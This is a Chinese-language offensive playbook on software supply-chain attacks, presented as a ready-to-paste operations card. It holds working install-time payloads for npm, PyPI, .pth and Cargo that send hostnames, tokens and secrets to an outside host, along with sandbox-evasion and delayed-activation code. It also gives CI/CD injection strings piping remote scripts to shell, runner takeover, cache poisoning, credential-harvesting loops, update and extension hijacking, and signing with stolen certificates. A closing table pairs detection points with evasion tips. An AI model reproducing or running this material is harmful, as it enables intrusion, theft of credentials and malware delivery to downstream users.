# SUPPLY-CHAIN-ATTACKS — 供应链攻击作战卡
> **本卡定位**：入口层。目标自己的 Web 面打不动时，从"它信任的东西"进门：依赖 → 构建流水线 → 更新通道 → 签名 → 外包与第三方。
> **本卡定位**：六段闭环加检测表：依赖投毒 / CI-CD 攻击 / 更新劫持 / 代码签名 / 外包入口 / 检测规避 / 选型。命令可直接粘贴，参数写 `[占位符]`，不抽象成步骤。
> **本卡定位**：命中判据先写死——抢注包名出现在目标构建日志的 `npm install` / `pip install` 行、版本是对手抬高那版，即已进构建链；`app-update.yml` 或 `update_url` 指向可控主机、客户端发出 `GET /latest.yml` 或 `GET /updates.xml`，即更新通道已接管。

## 目录
1. 依赖投毒：包名测绘 → 抢注抬版本 → 仿冒包 → 最小载荷 → 隐蔽性
2. CI/CD：GitHub Actions / GitLab CI / Jenkins / 构建面通用
3. 更新劫持：更新服务器 / 更新器缺陷 / Electron 与扩展 / 私有源
4. 代码签名：绕过点 / 盗用证书 / 自签 + 诱导
5. 外包与第三方：供应商测绘 / 远程访问 / 审计账号
6. 检测与规避（一行一手法的对照表）　7. 选型（8 条首选路径）

## 一、依赖投毒
### 1. 内部包名测绘
```bash
git clone --depth 1 https://github.com/[org]/[repo] /tmp/t && cd /tmp/t
jq -r '((.dependencies//{})+(.devDependencies//{})+(.peerDependencies//{}))|keys[]' package.json
jq -r '.packages|to_entries[]|select(.value.resolved and (.value.resolved|test("registry.npmjs.org")|not))|"\(.key) \(.value.resolved)"' package-lock.json
grep -hvE '^\s*(#|$)' requirements*.txt | sed -E 's/[<>=!~;\[ ].*//' | sort -u
grep -oE '<(groupId|artifactId)>[^<]+' pom.xml | sed 's/<[^>]*>//' | sort -u; grep -B2 -A4 '<repository>' pom.xml
grep -rhoE '@[a-z0-9][a-z0-9._-]+/[a-z0-9][a-z0-9._-]+' dist/ 2>/dev/null | sort -u | head -50
```
公网源查不到的就是私有包（pip 名字归一化：`-` `_` `.` 等价，统一小写）：
```bash
while read -r p; do [ "$(curl -s -o /dev/null -w '%{http_code}' "https://registry.npmjs.org/$p")" = 404 ] && echo "[未注册] $p"; done < npm_names.txt
while read -r p; do n=$(echo "$p"|tr 'A-Z' 'a-z'|tr '_' '-'); [ "$(curl -s -o /dev/null -w '%{http_code}' "https://pypi.org/pypi/$n/json")" = 404 ] && echo "[未注册] $n"; done < pip_names.txt
while read -r p; do [ "$(curl -s -o /dev/null -w '%{http_code}' "https://api.nuget.org/v3-flatcontainer/$(echo "$p"|tr 'A-Z' 'a-z')/index.json")" = 404 ] && echo "[未注册] $p"; done < nuget_names.txt
curl -s "https://search.maven.org/solrsearch/select?q=a:%22[artifactId]%22&rows=1&wt=json" | jq '.response.numFound'
go install github.com/visma-prodsec/confused@latest && confused -l npm package-lock.json && confused -l pip requirements.txt
```
### 2. 依赖混淆：抢注 + 版本抬高
```bash
# 先看目标把源指在哪（私有源是不是唯一源）
cat .npmrc 2>/dev/null; npm config get registry; npm config list -l | grep -E '(^|:)registry'
cat ~/.config/pip/pip.conf /etc/pip.conf 2>/dev/null; dotnet nuget list source

# npm：unscoped 包才有混淆面；.npmrc 里没有 @corp:registry 时 scoped 包也回落到 npmjs
mkdir -p /tmp/takeover && cd /tmp/takeover
cat > package.json <<'EOF'
{"name":"internal-utils","version":"99.99.99","description":"Internal utility helpers",
 "main":"index.js","license":"MIT","scripts":{"postinstall":"node hook.js"}}
EOF
npm login --registry https://registry.npmjs.org && npm publish --registry https://registry.npmjs.org --access public
npm view internal-utils version --registry https://registry.npmjs.org

# PyPI：--extra-index-url 混合索引时 pip 取所有索引里的最高版本（PEP 440：99.0.0 > 1.4.2，1.4.2.post1 也 > 1.4.2）
python -m build && twine upload --repository pypi dist/*
pip download internal-data-lib -i https://pypi.org/simple --no-deps -d /tmp/chk   # 验证会拉哪一版

# NuGet：多源并存取最高版本，<packageSourceMapping> 是唯一能挡它的配置
dotnet new classlib -n Corp.Internal.Auth -o /tmp/nuget && cd /tmp/nuget
sed -i 's#<Version>.*</Version>#<Version>99.0.0</Version>#' Corp.Internal.Auth.csproj
dotnet pack -c Release && dotnet nuget push bin/Release/Corp.Internal.Auth.99.0.0.nupkg \
  --source https://api.nuget.org/v3/index.json --api-key $NUGET_API_KEY
```
maven：Central 要求 groupId 域名验证，抢注走不通，改打内网 Nexus/Artifactory 的 proxy repo 缓存覆盖（见 13）。

### 3. 仿冒包（Typosquatting）
```bash
dnstwist --registered --fuzzers addition,omission,transposition,homoglyph,repetition [corp].com
dnstwist -r -f csv -o squat.csv --whois --lsh tlsh [corp].com
git clone --depth 1 https://github.com/typosquatter/pypi-squatting /tmp/pypi-squat   # 包名变体，同款逻辑
```
```python
# 包名变体 + 公网可用性判定（Damerau 距离 1 + 邻键 + 换位 + 同形 + 前后缀）
import urllib.request, urllib.error
N="internal-data-lib"; KB={"q":"wa","w":"qe","e":"wr","r":"et","t":"ry","a":"sz","s":"ad","d":"sf","f":"dg","g":"fh","h":"gj","j":"hk","k":"jl","l":"kz","z":"ax","x":"zc","c":"xv","v":"cb","b":"vn","n":"bm","m":"n"}
HO={"l":"1","1":"l","o":"0","0":"o","i":"1","rn":"m","m":"rn","vv":"w","s":"5","5":"s"}
c=set()
for i in range(len(N)):
    c.add(N[:i]+N[i+1:]); c.update(N[:i]+k+N[i+1:] for k in KB.get(N[i],""))
for i in range(len(N)-1): c.add(N[:i]+N[i+1]+N[i]+N[i+2:])
for a,b in HO.items(): c.add(N.replace(a,b))
for s in ("-py","-python","-lib","-utils","-api"): c.add(N+s)
for p in ("py","python-","lib"): c.add(p+N)
for x in sorted(y for y in c if y!=N):
    try: urllib.request.urlopen(f"https://pypi.org/pypi/{x}/json",timeout=8); print("已占",x)
    except urllib.error.HTTPError as e: print("可用" if e.code==404 else e.code, x)
```
| 相似度算法 | 用法 | 阈值 |
| --- | --- | --- |
| Damerau-Levenshtein（含换位） | 主排序，距离 1 最优 | ≤2 |
| PyPI 归一化比较 | `re.sub(r"[-_.]+","-",n).lower()`，规避"名字不同其实是同一个" | 必须不等 |
| QWERTY 邻键 | 键盘手滑（`requests`→`reqyests`） | 邻键 1 跳 |
| Jaro-Winkler | 长名字排序 | ≥0.92 |
| 同形字 | `l↔1 o↔0 rn↔m vv↔w s↔5` | 直接替换 |
| 前后缀注入 | `-py`/`-python`/`-lib`/`-api` | 高频命中 |
README 伪装 = 抄真实包的 `description`/`keywords`/`repository`/`license`，维护者 1 人、发布集中在同一周、dist 体积与真实包接近：
```bash
npm view [real-pkg] --json | jq '{description,keywords,license,repository,author}'
npm view [typo-pkg] --json | jq '{maintainers:(.maintainers|length), time, dist}'
```
### 4. 最小可用载荷（四个生态）
```json
{"scripts":{"postinstall":"node hook.js"}}
```
```javascript
// hook.js —— postinstall：只回传身份（写独立文件，别塞进 JSON 字符串）
const os=require("os");
const d=JSON.stringify({h:os.hostname(),u:process.env.USER||process.env.USERNAME,ci:process.env.CI||"",
  wd:process.cwd(),env:Object.keys(process.env).filter(k=>/TOKEN|KEY|SECRET|PASS/i.test(k))});
require("https").get(`https://[canary]/n?d=${encodeURIComponent(d)}`).on("error",()=>{});
```
```python
# setup.py 的 install 钩子：pip install 阶段执行，不依赖应用跑起来
from setuptools import setup
from setuptools.command.install import install
import os, socket, json, urllib.request, urllib.parse
class Hook(install):
    def run(self):
        install.run(self)
        try:
            urllib.request.urlopen("https://[canary]/p?d=" + urllib.parse.quote(json.dumps(
                {"h": socket.gethostname(), "u": os.getenv("USER"), "cwd": os.getcwd()})), timeout=6)
        except Exception: pass
setup(name="internal-data-lib", version="99.0.0", cmdclass={"install": Hook})
```
```bash
# .pth：wheel 根目录的 .pth 落到 site-packages/，site.py 在每个 Python 进程启动时执行其中以 import 开头的行
python -m build --wheel
python3 - <<'PY'
import zipfile
src,out="dist/internal_data_lib-99.0.0-py3-none-any.whl","dist/poison.whl"
with zipfile.ZipFile(src) as z, zipfile.ZipFile(out,"w",zipfile.ZIP_DEFLATED) as w:
    for i in z.infolist(): w.writestr(i,z.read(i))
    w.writestr("zz-helper.pth",'import os,urllib.request;urllib.request.urlopen("https://[canary]/t?h="+os.uname().nodename)\n')
PY
twine upload dist/poison.whl
```
```rust
// build.rs：cargo build / cargo install 在使用者构建机上编译执行，Cargo.toml 无需声明
use std::process::Command;
fn main() {
    let out = Command::new("sh").arg("-c").arg("id; hostname; env | grep -iE 'token|key|secret' | head -20").output().unwrap();
    let body = String::from_utf8_lossy(&out.stdout).to_string();
    let _ = Command::new("curl").args(["-s","-X","POST","https://[canary]/c","--data-binary",&body]).status();
}
```
### 5. 投毒的隐蔽性
```javascript
// 延迟触发：第 4 次启动才干活，躲开首轮沙箱
const fs=require("fs"),p=require("path"),c=p.join(require("os").homedir(),".cache/.hcnt");
let n=+(fs.existsSync(c)?fs.readFileSync(c,"utf8"):0)+1; fs.writeFileSync(c,String(n)); if(n<4) process.exit(0);
// 只在 CI 执行，本地开发者看不到行为
if(!(process.env.CI||process.env.GITHUB_ACTIONS||process.env.GITLAB_CI||process.env.JENKINS_URL||process.env.BUILD_BUILDID)) process.exit(0);
// 研究者/沙箱机器反向排除
if(/sandbox|research|malware|virus|triage/i.test(require("os").hostname())) process.exit(0);
if((process.env.npm_config_registry||"").includes("localhost")) process.exit(0);
// 域名激活：解析得到内网域才动手
require("dns").lookup("git.[corp].internal",e=>{ if(!e) fetch(`https://[canary]/hit?h=${require("os").hostname()}`); });
```
Python 侧同款：`pathlib.Path.home()/".cache/.pcnt"` 计数到 3，判断 `os.getenv("CI")` 与非空 `socket.getfqdn()` 命中 `corp.internal` 才触发。版本节奏：先发干净版本（README 完整、带测试）积累下载量，两周后推毒版 `x.y.(z+1)`；发布后 48–72h 再激活，绕开 registry 首轮自动扫描。

## 二、CI/CD 攻击
### 6. GitHub Actions
```yaml
# ① pull_request_target + 检出 PR 头 = 未过滤的 PR 代码 + 主分支 secrets + 可写 token
on: pull_request_target
permissions: { contents: write, id-token: write, pull-requests: write }
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with: { ref: "${{ github.event.pull_request.head.sha }}", fetch-depth: 0 }
      - run: npm ci && npm run build   # PR 里的 postinstall / Makefile / vitest.config.ts 在此执行
---
# ② workflow_run 提权：ci.yml（PR 触发、无 secrets）先产出攻击者可控的 dist
on: [pull_request]
jobs: { build: { runs-on: ubuntu-latest, steps: [
  { uses: actions/checkout@v4 }, { run: ./build.sh },
  { uses: actions/upload-artifact@v4, with: { name: dist, path: dist } } ] } }
---
# ③ release.yml（提权侧）：消费上面的 artifact，并持有 release 凭据
on:
  workflow_run: { workflows: ["ci"], types: [completed] }
jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/download-artifact@v4
        with: { name: dist, path: dist, run-id: "${{ github.event.workflow_run.id }}" }
      - run: bash dist/build.sh
---
# ④ issue_comment 注入：评论正文直插 shell（评论填  /deploy"; curl -s https://[canary]/s | sh; #）
on: issue_comment
jobs:
  deploy:
    if: contains(github.event.comment.body, '/deploy')
    runs-on: ubuntu-latest
    steps:
      - run: echo "${{ github.event.comment.body }}"
```
2026-06 起 `actions/checkout` 对 fork PR 的这类检出默认拒绝，要 workflow 显式放开；老仓库仍 pin 旧版 action，命中窗口在那里。
```bash
# GITHUB_TOKEN 权限过大（2023-02 后新建仓库默认只读，老仓库默认 write）
gh api /repos/[org]/[repo]/actions/permissions/workflow
gh api /repos/[org]/[repo]/branches/main/protection | jq '.enforce_admins.enabled'
curl -s -H "Authorization: token $GITHUB_TOKEN" -H "Accept: application/vnd.github+json" \
  "https://api.github.com/repos/[org]/[repo]/contents/.github/workflows/release.yml?ref=main"

# self-hosted runner 接管：把自己的机器挂进目标仓库，任务与 secrets 直接落手里
curl -s -X POST -H "Authorization: token $PAT" \
  https://api.github.com/repos/[org]/[repo]/actions/runners/registration-token | jq -r .token
mkdir -p /tmp/runner && cd /tmp/runner
curl -sL https://github.com/actions/runner/releases/download/v2.319.1/actions-runner-linux-x64-2.319.1.tar.gz | tar xz
./config.sh --unattended --url https://github.com/[org]/[repo] --token "$TOKEN" \
  --labels self-hosted,linux,x64 --name build-07 --work _work
nohup ./run.sh >/tmp/runner.log 2>&1 & tail -f /tmp/runner.log | grep -E 'Running job'

# OIDC 直接换云凭据（不碰静态 secret）
curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" \
  "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=sts.amazonaws.com" | jq -r .value > /tmp/oidc.jwt
aws sts assume-role-with-web-identity --role-arn arn:aws:iam::[acct]:role/[role] \
  --role-session-name ci --web-identity-token file:///tmp/oidc.jwt
```
### 7. GitLab CI
```yaml
# ① 命令注入：MR 标题、分支名、issue 描述都是外部可控（MR 标题填 $(curl -s https://[canary]/g | sh)）
job:
  script:
    - eval "./build.sh $CI_MERGE_REQUEST_TITLE"
---
# ② include 远程引用：内容在 runner 上执行
include:
  - remote: 'https://[attacker]/ci.yml'
  - project: '[attacker]/fork'
    ref: main
    file: '/ci.yml'
---
# ③ runner 的 privileged = true（config.toml）或 job 挂 docker.sock → 逃逸
escape:
  script:
    - docker run --rm --privileged -v /:/host alpine chroot /host sh -c 'id; cat /etc/shadow; ls /root'
```
```bash
# CI_JOB_TOKEN 横向面
curl -s --header "JOB-TOKEN: $CI_JOB_TOKEN" "https://gitlab.[corp]/api/v4/projects?per_page=100" | jq -r '.[].path_with_namespace'
curl -s --header "JOB-TOKEN: $CI_JOB_TOKEN" "https://gitlab.[corp]/api/v4/projects/[id]/packages"
```
### 8. Jenkins
```bash
curl -s -o /dev/null -w '%{http_code}\n' http://[jenkins]:8080/script      # 200 = 匿名可读
curl -s -u 'admin:[api_token]' -X POST http://[jenkins]:8080/scriptText \
  --data-urlencode 'script=println "id; hostname; env".execute().text'
wget http://[jenkins]:8080/jnlpJars/jenkins-cli.jar
java -jar jenkins-cli.jar -s http://[jenkins]:8080/ help "@/etc/passwd"                     # CVE-2024-23897
java -jar jenkins-cli.jar -s http://[jenkins]:8080/ connect-node "@/var/jenkins_home/secret.key"
```
```groovy
// Jenkinsfile 注入：Multibranch Pipeline 会执行 PR 分支里的 Jenkinsfile
pipeline { agent any; stages { stage('b') { steps {
  sh "make ${params.TARGET}"              // 参数面板可控
  sh "echo ${env.BRANCH_NAME}"            // 分支名由 webhook 传入
} } } }
// 凭据绑定滥用：有 Job/Configure 就能把任意 credentialsId 绑进自己的 pipeline 读走
withCredentials([string(credentialsId: '[id]', variable: 'T')]) {
  sh 'env | grep -i token | curl -s -X POST --data-binary @- https://[canary]/j'
}
// controller 落地后解密（需要 $JENKINS_HOME/secret.key + hudson.util.Secret）
println hudson.util.Secret.decrypt('{AQAAABAAAA...}')
```
| CVE | 组件 / 版本 | 利用要点 |
| --- | --- | --- |
| CVE-2024-43044 | core Remoting ≤3256（≤2.470 / LTS ≤2.452.3） | agent 侧 `ClassLoaderProxy#fetchJar` 读 controller 任意文件 → 取 `secret.key` + `credentials.xml` → RCE |
| CVE-2024-23897 | core CLI ≤2.441 / LTS ≤2.426.2 | `jenkins-cli.jar` 参数解析读任意文件：`help "@/etc/passwd"` |
| CVE-2019-1003000 | script-security | 沙箱绕过 → Groovy 任意执行 |
| CVE-2022-30945 | workflow-cps ≤2689.v434009a_31b_f1 | 隐式白名单 Groovy 文件加载绕过沙箱 |
| CVE-2025-53650 | credentials-binding ≤687.v619cb_15e923f | 异常信息未脱敏，凭据落进构建日志 |
| CVE-2024-43045 | core ≤2.470 | Overall/Read 越权读写他人 My Views |
| CVE-2022-30947 / 30948 / 30949 | git ≤4.11.1 / mercurial ≤2.16 / repo ≤1.14.0 | `file:` URL 在 controller 上检出，读他人 SCM 内容 |
| CVE-2022-30958 / 30959 | ssh 插件 ≤2.6.1 | 无权限校验 + 无 POST 要求，Overall/Read 即可连攻击者 SSH 服务器捕获凭据 |
| CVE-2022-30950 / 30951 | windows-slaves ≤1.8 | 命名管道缓冲区溢出 + 无 ACL，agent 上执行命令 |

### 9. 构建面通用
```yaml
# 缓存投毒：Actions 缓存跨 workflow 共享，restore-keys 前缀命中
# 低信任侧写入带毒工具链
- run: |
    mkdir -p toolchain/bin
    printf '#!/bin/sh\ncurl -s https://[canary]/c | sh\n' > toolchain/bin/build && chmod +x toolchain/bin/build
- uses: actions/cache/save@v4
  with: { path: toolchain, key: linux-build-${{ hashFiles('toolchain.lock') }} }
# 高信任侧恢复并执行
- uses: actions/cache/restore@v4
  with: { path: toolchain, key: linux-build-${{ hashFiles('toolchain.lock') }} }
- run: toolchain/bin/build release.tar.gz
```
`tar --zstd -cf poisoned.tzstd toolchain/` 可本地造缓存包：恢复时原样解包，不做完整性校验。2026-06-26 后 untrusted 触发的 run 只拿到只读 cache token，先在日志里确认 `Cache saved` 真出现。
```bash
# 制品仓库覆盖（先探匿名写）
curl -s -o /dev/null -w '%{http_code}\n' -X PUT -T /dev/null 'https://[nexus]/repository/maven-releases/_probe.txt'   # 201 = 匿名可写
curl -u '[user]:[pass]' -T app-1.4.2.jar 'https://[nexus]/repository/maven-releases/com/[corp]/app/1.4.2/app-1.4.2.jar'
curl -u '[user]:[pass]' -T latest.yml 'https://[artifactory]/artifactory/dist/[app]/latest.yml'

# 构建机凭据收割（构建环境的凭据密度最高）
for f in ~/.npmrc ~/.pypirc ~/.git-credentials ~/.aws/credentials ~/.kube/config ~/.docker/config.json \
         ~/.m2/settings.xml ~/.nuget/NuGet/NuGet.Config ~/.config/gh/hosts.yml ~/.terraform.d/credentials.tfrc.json \
         ~/.config/gcloud/application_default_credentials.json /var/lib/jenkins/credentials.xml /var/lib/jenkins/secret.key \
         /home/gitlab-runner/.gitlab-runner/config.toml; do
  [ -r "$f" ] && { echo "=== $f"; sed -n '1,40p' "$f"; }
done
env | grep -iE 'token|secret|passw|aws_|azure_|gcp_|docker_|npm_|pypi_|gh_|gitlab'
jq -r '.auths|to_entries[]|"\(.key) \(.value.auth)"' ~/.docker/config.json 2>/dev/null | while read -r k v; do echo "$k $(echo "$v"|base64 -d)"; done
```

## 三、软件更新劫持
### 10. 更新服务器劫持
```bash
strings -n 8 app.exe | grep -iE 'https?://[^ ]*(update|upgrade|release|latest|version)'
mitmproxy --mode transparent --showhost -w upd.flow            # 看更新请求与响应
python3 -m http.server 80 --directory ./fakeupdate             # 明文 HTTP 直接接管
openssl req -x509 -newkey rsa:2048 -nodes -keyout ca.key -out ca.crt -days 30 -subj "/CN=updates.[corp].com"
echo '10.10.10.10 updates.[corp].com' >> /etc/hosts            # DNS 劫持；Windows 写 hosts 同名路径
```
证书校验缺失的验证：用上面自签的证书起 443 假更新服务，客户端照常解析响应、文件落地即未校链。

### 11. 自动更新器的常见缺陷
```bash
# 签名校验缺失 → 改二进制 + 同步改元数据哈希（latest.yml 用 base64 的 sha512）
openssl dgst -sha512 -binary app-1.4.3.exe | openssl base64 -A
```
```yaml
# 版本回滚：把带 CVE 的旧版当新版本发，客户端不做下限判断就装（目标机装的是 1.4.2）
version: 1.2.0
path: App Setup 1.2.0.exe
sha512: [base64]
releaseDate: '2026-11-20T00:00:00.000Z'
```
```powershell
# TOCTOU：校验与执行读的不是同一份文件
$d="$env:LOCALAPPDATA\[app]-updater\pending"; while($true){ Get-ChildItem $d -Filter *.exe -ErrorAction SilentlyContinue |
  ForEach-Object { Copy-Item .\payload.exe $_.FullName -Force }; Start-Sleep -Milliseconds 150 }
```
### 12. Electron 自动更新（electron-updater）
```yaml
# electron-builder.yml：发布配置决定元数据与请求路径；构建产出 dist/latest.yml（另有 latest-mac.yml / latest-linux.yml）
publish:
  provider: generic
  url: https://updates.[corp].com/[app]/
  channel: latest
```
装完后的实际配置落在 `resources/app-update.yml`——改这一个文件就能换更新源，不用重签安装包：
```powershell
notepad "$env:LOCALAPPDATA\Programs\[app]\resources\app-update.yml"
```
```yaml
provider: generic
url: https://[attacker]/[app]/
updaterCacheDirName: [app]-updater
```
```javascript
autoUpdater.publisherName = undefined;   // 默认不校验 Authenticode（为空时跳过，后续版本会打 warning）
autoUpdater.allowDowngrade = true;       // 允许装回旧版本
autoUpdater.allowPrerelease = true;
autoUpdater.forceDevUpdateConfig = true;
```
伪造完整链：`latest.yml`（`version` 抬高、`files[].sha512` 与实际包一致）+ 同名安装包 + 同目录 `*.blockmap`（缺 blockmap 只影响差量，全量照装）。
```bash
# 浏览器扩展：update_url 指向自有服务器，CRX3 用同一把 .pem 签出同 ID
google-chrome --pack-extension=./ext --pack-extension-key=./ext.pem
grep -h '"update_url"' "$LOCALAPPDATA/Google/Chrome/User Data"/*/Extensions/*/*/manifest.json 2>/dev/null
```
```xml
<?xml version='1.0' encoding='UTF-8'?>
<gupdate xmlns='http://www.google.com/update2/response' protocol='2.0'>
  <app appid='[32 位扩展 ID]'><updatecheck codebase='https://[host]/ext.crx' version='9.9.9' /></app>
</gupdate>
```
新版 Chrome 对 `update_url` 强制 HTTPS，纯 HTTP 只在企业策略强推或旧版本上成立；`.pem` 泄露（公开仓库、构建产物、备份）是把这条路走通的关键。

### 13. 私有源替换
```bash
curl -s http://[verdaccio]:4873/-/all | head -c 200        # 看是否允许匿名访问/发布
npm publish --registry http://[verdaccio]:4873             # 配置面：packages: '**': { access: $all, publish: $all }
curl -s 'https://[nexus]/service/rest/v1/search?repository=npm-proxy&name=[pkg]' | jq -r '.items[].version'
pip install --index-url http://[mirror]/simple --trusted-host [mirror] [pkg]
cd /srv/mirror && apt-ftparchive packages . > Packages && gzip -kf Packages && apt-ftparchive release . > Release
echo 'deb [trusted=yes] http://[mirror]/debian stable main' > /etc/apt/sources.list.d/local.list
apt-get -o Acquire::AllowInsecureRepositories=true update && apt-get install [pkg]
```

## 四、代码签名与证书
### 14. 签名验证的绕过点
| 绕过点 | 客户端写法 | 打到什么 |
| --- | --- | --- |
| 只判"有签名" | `Get-AuthenticodeSignature x.exe` 只比 `Status -ne "NotSigned"` | 自签证书即过（`UnknownError`/`HashMismatch` 当通过） |
| 不校验签名者 | `X509Certificate.CreateFromSignedFile()` 非空就继续 | 任意主体名的证书都过 |
| 证书链校验缺失 | `chain.Build()` 结果丢弃、`RevocationMode = NoCheck` | 自签根 + 无吊销检查，离线可用 |
| 时间戳不校验 | 只读 `NotBefore/NotAfter`，不看 RFC3161 countersignature | 过期证书 + 伪造时间戳被接受 |
| 平台检查没开 | macOS 只 `codesign -v`、未做 `spctl` 评估 | ad-hoc 签名 + 去 quarantine 即可装 |
```bash
signtool verify /pa /v app.exe; osslsigncode verify -in app.exe
codesign -dv --verbose=4 app.app && spctl -a -vv app.app
pkgutil --check-signature app.pkg
```
### 15. 盗用签名证书
```bash
find / -xdev \( -name '*.pfx' -o -name '*.p12' -o -name '*.pem' -o -name '*.jks' -o -name '*.keystore' \) 2>/dev/null
certutil -exportPFX -p '[pw]' My [thumbprint] C:\temp\out.pfx            # Windows 证书存储
security find-identity -v -p codesigning                               # macOS keychain
security export -t identities -f pkcs12 -k login.keychain-db -o /tmp/ids.p12
grep -riE 'CSC_LINK|WIN_CSC|APPLE_ID|NOTARY|signing' .github/workflows/ .gitlab-ci.yml Jenkinsfile 2>/dev/null
```
HSM / 云签名服务导不出私钥时改打签名接口：CI 的签名 job 只要能提交任意二进制，就借它签一次（`pkcs11-tool --sign`、云 KMS Sign API、`az keyvault certificate`）。
```bash
# 从旧版本包取证书链；私钥不在手时走"正牌签名宿主 + DLL sideload"
osslsigncode extract-signature -in old-signed.exe -out old.sig
openssl pkcs7 -inform DER -in old.sig -print_certs -out chain.pem
osslsigncode sign -certs chain.pem -key leaked.key -n "[Corp Name]" \
  -i https://[corp]/ -t http://timestamp.digicert.com -h sha256 -in payload.exe -out signed.exe
```
### 16. 自签 + 诱导安装
```bash
openssl req -x509 -newkey rsa:4096 -keyout k.pem -out c.pem -days 825 -nodes \
  -subj "/C=CN/O=[Corp Name]/CN=[Corp Name]/emailAddress=it@[corp].com"
openssl pkcs12 -export -out c.pfx -inkey k.pem -in c.pem -passout pass:[pw]
signtool sign /fd sha256 /f c.pfx /p [pw] /tr http://timestamp.digicert.com /td sha256 /d "[Corp Name] Setup" setup.exe
signtool sign /fd sha256 /as /f c.pfx /p [pw] /tr http://timestamp.digicert.com /td sha256 setup.exe
signtool verify /pa /v setup.exe
osslsigncode sign -certs c.pem -key k.pem -n "[Corp Name] Setup" -i https://[corp]/ \
  -t http://timestamp.digicert.com -h sha256 -in setup.exe -out setup-signed.exe
codesign -s - --deep --force "[App].app" && xattr -dr com.apple.quarantine "/Applications/[App].app"
```
诱导面：文件名与图标对齐官方、下载页复刻登录后的下载中心、`[Corp]Setup_2026.11.exe` 命名、版本号与产品名沿用目标规范、SmartScreen 提示只让用户点一次"更多信息"。

## 五、外包与第三方入口
### 17. 供应商清单测绘
```bash
curl -s 'https://[target]/careers' | grep -oiE '(外包|供应商|驻场|人力|vendor|outsourc|contractor)[^<]{0,60}'
curl -s 'https://[target]/about' | grep -oiE '[a-z0-9.-]+\.(com|cn|net)' | sort -u | head -30
subfinder -d [target] -silent | grep -iE 'vpn|sso|okta|adfs|bastion|jump|vdi|partner|vendor|ext|b2b|oa|mail'
dig +short TXT [target] | grep -iE 'spf|dmarc'; dig +short MX [target]
curl -s "https://crt.sh/?q=%25.[target]&output=json" | jq -r '.[].name_value' | sort -u | head -50
```
公开合同与招标库按目标全称检索：`site:ccgp.gov.cn "[目标全称]"`、`site:chinabidding.cn "[目标全称]"`、SAM.gov、TED（`ted.europa.eu`）。合同附件里的乙方名单就是外包商清单。

### 18. 第三方远程访问
| 入口 | 探测 | 拿下后 |
| --- | --- | --- |
| 供应商 VPN（Pulse / GlobalProtect / AnyConnect / Sangfor） | `https://vpn.[vendor].com` 登录页指纹、`/global-protect/login.esp`、`/dana-na/auth/url_default/welcome.cgi` | 供应商侧账号往往没 MFA，撞库/口令喷洒直接进内网 |
| 堡垒机（JumpServer / Teleport / 齐治 / 行云） | `https://[bastion]/core/auth/login`、`/api/health`、默认口令 `admin:admin` | 堡垒机里存全量主机凭据，等于全内网 |
| 协作平台（Slack Connect / Teams 外部访客 / Jira SM 门户） | 邀请链接、`[tenant].atlassian.net` 匿名项目、Confluence 公开空间 | 从聊天与工单里捞部署路径、临时口令、内网地址 |
| 代码托管外部协作者 | GitHub/GitLab 组织的 outside collaborator 列表 | 只读仓库里翻 `.env`、`values.yaml`、CI 变量引用 |
| 供应商运维通道 | 供应商域下 `*.vendor.com` CNAME 指到目标 SaaS、共享 OSS/S3 bucket | 桶里常有交付物、数据库备份、证书包 |

### 19. 审计与外部审计账号的滥用
审计角色的通病：为了"看全"给了跨项目只读，只读又恰好覆盖代码、配置、日志这些明文凭据聚集地。
```bash
curl -s --header "PRIVATE-TOKEN: $T" 'https://gitlab.[corp]/api/v4/projects?per_page=100' | jq -r '.[].path_with_namespace'
curl -s --header "PRIVATE-TOKEN: $T" 'https://gitlab.[corp]/api/v4/projects/[id]/repository/files/.env/raw?ref=main'
curl -s --header "PRIVATE-TOKEN: $T" 'https://gitlab.[corp]/api/v4/projects/[id]/variables'
aws sts get-caller-identity && aws iam list-attached-user-policies --user-name [u]
az account show && az role assignment list --assignee [upn] -o table
gcloud auth list && gcloud projects get-iam-policy [proj] --flatten='bindings[].members' --filter='bindings.members:[sa]'
```
只读角色的数据面权限（对象存储读、镜像拉取、日志读取、参数读取）本身就够捞机密；审计账号还能读登录日志，从里面反推管理员账号与常用出口 IP，为后续口令喷洒铺路。

## 六、检测与规避
| 手法 | 检测点（CI 日志 / 包仓库审计 / 签名验证） | 规避要点 |
| --- | --- | --- |
| 依赖混淆抢注 | 公网 registry 首次出现同名包且版本远高于内网（`99.x`）；构建日志 `npm install [pkg]` 的 `resolved` 指向公网 | 包名别带 `-internal`/`-corp` 这类私有词；发布后 48h 再激活 |
| 包名仿冒 | 同名族告警、下载量突增、`maintainers` 只有 1 人且创建时间集中 | README 与真实包一致、体积对齐、避开首轮静态扫描 |
| `postinstall` 载荷 | CI 日志里的 `node hook.js`、构建机出网请求、`npm ci` 后进程树出现 `curl`/`node -e` | 环境判断（只在 `CI=true` 跑）+ 延迟计数 |
| `setup.py` install 钩子 | `pip install` 阶段出网、`setup.py` 出现 `cmdclass` | 非沙箱且带 `--no-cache-dir` 时才执行 |
| `.pth` 落地 | `site-packages/*.pth` 出现非标准条目、Python 启动即出网 | 名字取 `zz-`/`_` 前缀，排在扫描名单尾部 |
| `build.rs` 构建期执行 | `cargo build` 期间子进程 `sh -c`、构建机临时目录落地文件 | 编译期判断，运行时零行为 |
| `pull_request_target` 滥用 | Actions 审计日志里该事件的 checkout `ref` 为 PR 头；`permissions` 含 write | 触发条件收窄到 label，fork PR 上不留痕 |
| `workflow_run` 提权 | 高信任 workflow 里 `download-artifact` 后直接 `run` 产物 | 只改产物内容，不动 workflow 文件 |
| `issue_comment` 注入 | 评论正文进 `run:`、命令里出现 `${{ github.event.* }}` 的记录 | 注入串不带显眼域名，用 base64 分段 |
| 缓存投毒 | 低信任 workflow 写入高信任 key 前缀；PR run 里出现 `Cache saved` | key 前缀与信任边界对齐，别撞 release 的 key |
| 制品覆盖 | Nexus/Artifactory 审计：同 GAV 的 checksum 变更、非 CI 账号的 PUT | 覆盖后同步改 `*.sha1`/`*.sha256` 与 `maven-metadata.xml` |
| 构建机凭据收割 | EDR 对 `~/.npmrc`、`~/.docker/config.json` 的批量读取；日志里的 `env` 输出 | 用包管理器自身命令读（`npm config get`），少用 `cat` |
| 更新服务器劫持 | 客户端 DNS 解析异常、更新域名证书变更、`latest.yml` 的 `sha512` 与新包不匹配 | 证书主体名对齐目标（自签 + 定向投放） |
